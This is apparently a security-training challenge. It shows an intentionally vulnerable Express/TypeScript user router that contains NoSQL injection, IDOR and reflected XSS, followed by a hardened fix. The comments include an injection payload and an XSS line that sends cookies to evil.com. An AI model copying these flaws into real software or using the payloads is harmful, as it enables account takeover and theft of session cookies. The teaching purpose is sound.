# Security Audit & Hardening Challenge 🏋️‍♂️

Below is a buggy, highly vulnerable Express router file handling user profiles. Your job is to act as a **Security Engineer**, identify the flaws, and refactor the code to secure the application.

---

## ❌ The Vulnerable Code

Identify the **three critical security vulnerabilities** in this file:

```typescript
import { Request, Response } from "express";
import { User } from "./models/User";

// 1. LOGIN CONTROLLER
export const login = async (req: Request, res: Response) => {
  // Hackers pass: { "email": { "$ne": null } }
  const user = await User.findOne({
    email: req.body.email,
    password: req.body.password,
  });

  if (!user) {
    return res.status(401).json({ message: "Invalid credentials" });
  }

  res.status(200).json({ token: "fake-jwt-token" });
};

// 2. UPDATE PROFILE CONTROLLER
export const updateProfile = async (req: any, res: Response) => {
  const userId = req.params.id; // Target user
  const loggedInUser = req.user; // Authenticated user via JWT middleware

  // Update without checking if loggedInUser.id matches userId!
  const updatedUser = await User.findByIdAndUpdate(
    userId,
    { $set: req.body },
    { new: true }
  );

  res.status(200).json(updatedUser);
};

// 3. USER FEEDBACK ROUTE (HTML RENDER)
export const renderFeedback = (req: Request, res: Response) => {
  const queryMessage = req.query.msg as string; // User input query

  // Directly rendering raw user query in HTML without escaping!
  // Hackers send: ?msg=<script>fetch("http://evil.com?cookie=" + document.cookie)</script>
  res.send(`
    <html>
      <body>
        <h1>Feedback Received:</h1>
        <p>${queryMessage}</p>
      </body>
    </html>
  `);
};
```

---

## 🎯 Your Task
1. **Identify** the three vulnerabilities (by name).
2. **Refactor** the code using sanitizers, validators, ownership constraints, and HTML escaping libraries to resolve the exploits.

---

## 💡 Reveal the Security Hardened Solution

<details>
<summary><b>👉 Click here to reveal the Secured Code and explanation</b></summary>

### 🛠️ Hardened Security Solution (TypeScript)

To solve these exploits, we install `mongo-sanitize` to stop query injection, implement ownership authorization checks to stop IDOR, and use `escape-html` or string replacement to block XSS execution.

```typescript
import { Request, Response } from "express";
import sanitize from "mongo-sanitize";
import escapeHtml from "escape-html";
import { User } from "./models/User";

// ==========================================
// 1. SECURED LOGIN (Pre-Sanitized)
// ==========================================
export const login = async (req: Request, res: Response) => {
  // mongo-sanitize strips query operator properties (e.g. $ne, $gt)
  const sanitizedEmail = sanitize(req.body.email);
  const sanitizedPassword = sanitize(req.body.password);

  const user = await User.findOne({
    email: sanitizedEmail,
  });

  // Verify passwords using database instance method comparison (safe from timing attacks)
  if (!user || !(await user.isPasswordCorrect(sanitizedPassword))) {
    return res.status(401).json({ message: "Invalid email or password." });
  }

  res.status(200).json({ token: "secure-jwt-token" });
};

// ==========================================
// 2. SECURED UPDATE PROFILE (IDOR Resolved)
// ==========================================
export const updateProfile = async (req: any, res: Response) => {
  const userId = req.params.id; // Target user from URL
  const loggedInUserId = req.user.id; // Authenticated user ID from JWT
  const userRole = req.user.role;

  // 🔒 Authorization Guard: Users can only edit their OWN profile (unless Admin)
  if (userId !== loggedInUserId && userRole !== "admin") {
    return res.status(403).json({ 
      success: false, 
      message: "Access Denied: You cannot update another user's profile." 
    });
  }

  // Sanitizing request updates to only allow safe fields
  const allowedFields = ["name", "phoneNumber"];
  const updates: Record<string, any> = {};
  for (const key of Object.keys(req.body)) {
    if (allowedFields.includes(key)) {
      updates[key] = req.body[key];
    }
  }

  const updatedUser = await User.findByIdAndUpdate(
    userId,
    { $set: updates },
    { new: true, runValidators: true }
  ).select("-password"); // Exclude hash

  res.status(200).json(updatedUser);
};

// ==========================================
// 3. SECURED HTML FEEDBACK (XSS Blocked)
// ==========================================
export const renderFeedback = (req: Request, res: Response) => {
  const queryMessage = (req.query.msg as string) || "";

  // Escaping the input query. Converts <script> to &lt;script&gt;
  // This renders the text inside the browser without executing it as JS code!
  const safeMessage = escapeHtml(queryMessage);

  res.send(`
    <html>
      <body>
        <h1>Feedback Received:</h1>
        <p>${safeMessage}</p>
      </body>
    </html>
  `);
};
```

### 🧠 Exploit Resolution Details:
1. **NoSQL Injection (Fix 1):** Using `mongo-sanitize` strips out MongoDB operators, forcing the input to be parsed strictly as a string value.
2. **IDOR / BOLA (Fix 2):** Adding the guard check (`userId !== loggedInUserId`) stops users from editing random accounts by changing the ID parameter in the HTTP call.
3. **XSS (Fix 3):** Running `escapeHtml()` sanitizes HTML tags. Any injected `<script>` tags are encoded harmlessly as text characters, preventing malicious scripts from executing in the visitor's browser.
</details>
